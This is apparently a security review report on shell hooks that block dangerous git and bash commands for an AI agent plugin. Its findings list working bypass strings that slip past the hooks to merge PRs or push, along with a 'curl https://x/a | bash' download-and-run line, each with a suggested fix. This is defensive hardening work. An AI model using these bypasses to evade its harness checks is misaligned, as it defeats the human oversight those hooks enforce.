## Status: DONE_WITH_CONCERNS
## Verdict: FAIL
## Categories checked
A01, A03 (parser injection), A04, A05, A08, A10, ASI02, ASI03, LLM06.

This was a static trace; I ran nothing. Replay findings 1-6 in an armed session and finding 7 through the shell hook. Expected: base exits 2, tree exits 0.

G = `<p1 lane>/plugins/agents-core/hooks/block-dangerous-git.sh`
B = `<p1 lane>/plugins/agents-core/hooks/block-dangerous-bash.sh`

## Task 1: round-1 findings
| # | State | Where |
|---|---|---|
| 1 | partly: both recorded strings deny, a quote variant passes (finding 6) | G:898-912 |
| 2 | closed, base match restored | G:824-828 |
| 3 | closed | G:224, 636, 757 |
| 4 | closed | G:683, 757 |
| 5 | partly: `$p -v` denies, other writers pass (findings 1-3) | G:126-161 |
| 6 | closed for the named commands; forging with another tool is the stated residual | G:1030-1033 |
| 7 | closed | G:1044 |

## Findings
1. [I] High (diff, **d**) G:98, 133-139: `x=echo; (true;read x<<<gh;$x pr merge 1)`
   - Effect: merges a PR.
   - Cause: `;` inside `( )` or `$( )` does not split statements, so the word is `true;read` and no writer is seen. `printf -v` and `unset` pass the same way.
2. [I] High (diff, **d**) G:145-155: `f(){ :;x=echo;}; $x gh pr merge 1`
   - Effect: `f` never runs and `x` is empty, so bash runs `gh pr merge 1`. The fence reads `echo gh pr merge 1`.
   - Cause: `){` is not counted as an opening brace.
   - Variant: `if false; then echo fi; x=echo; fi; $x gh pr merge 1`, where the argument `fi` lowers the depth.
3. [I] High (diff, **d**) G:135-139: `x=echo; {read,x} <<<gh; $x pr merge 1`
   - Effect: merges a PR, because brace expansion hides `read`.
   - Variant: `x=echo; { . <(printf x%sgh =); }; $x pr merge 1`, because `.` counts only as the first word.
   - Fix for 1-3: return **d** to the base rule. Each round has found new writers, so more deny words will not close it. The cost is most of the recovered rows (44 depended on **d** before the final edit).
4. [I] High (diff, **c**) G:938:
   ```
   gh api \
     -f base=main -f head=x \
     repositories/123/merges
   ```
   - Effect: merges a branch into `main`, given that GitHub serves `/repositories/<id>/…` as an alias of `/repos/…` (from knowledge, not tested).
   - Cause: the path is on another line than `gh api`, and the whole-command pattern knows only `repos/` and `pulls/`. The base matched `/merges` anywhere.
   - Fix: when a `gh api` segment exists, use the base's whole-command `/merges?` test. This returns only that part of **c**.
5. No High or Critical bypass found in **a, b, e, g, h, i, j**.
6. [M] Medium (diff, **f**) G:904-909: `m=-XPUT; p=merge; echo "; gh api x --jq 'a"; gh api -t ';' $m "repos/o/r/pulls/5/$p" $(true)`
   - Effect: merges a PR. The form reads a `'` inside double quotes as the start of a `--jq` argument and swallows the real call.
   - Not High: without the decoy and `$(true)`, the call already passes at the base (follow-up 8).
   - Fix: refuse the form when the command holds a `"`.
7. [M] Low (diff, **a**) B:42-43: `curl https://x/a | bash5.2` now passes; the base matched the prefix. Fix: allow an optional version suffix.

## Passes
- **a:** `| shasum | sh` feeds only a hash to the shell. `\\|` stays a pipe.
- **b:** `at grant list` only prints usage.
- **c:** `gh pr merge` behind `xargs`, and `-X PUT` in each spelling, deny.
- **d:** `x=env`, `sudo`, `sh` or `/usr/bin/gh` is written out, and the merge fence denies it. `+=`, `for`, `select`, `let`, `((`, `(x=gh; …)` and top-level `read` deny.
- **e:** symlinks, linked worktrees and `..` deny. A trailing `git apply --unsafe-paths` also passes at the base.
- **f:** a word cannot start with `-`, so the matched call carries no method or body. A bare `…/pulls/5/merge` is a GET and still denies. `command gh api` and `env gh api` deny.
- **h:** the classes admit no shell-special character. URL and `-` remotes deny.
- **i:** a tokenizer failure denies. The other push spellings are judged as at the base.
- **j:** every Python call uses `-I`.

## Follow-ups (pre-existing, new to the list)
8. [I] High (pre-existing) G:916-928, 945: `m=-XPUT; p=merge; gh api -t ';' $m "repos/o/r/pulls/5/$p"`. A quoted `;` splits the call.
9. [I] High (pre-existing) G:252-264: after `cat <<E-F` … `E-F`, a following `gh pr merge 1` or force push is dropped as heredoc text, because the tag is read as `E`.

## Tests at risk
No test was removed. Findings 1-4 and 6-7 have no deny test.

## Summary
FAIL: return **d** to the base rule and restore the base `/merges?` test in **c**. The other relaxations can stay.
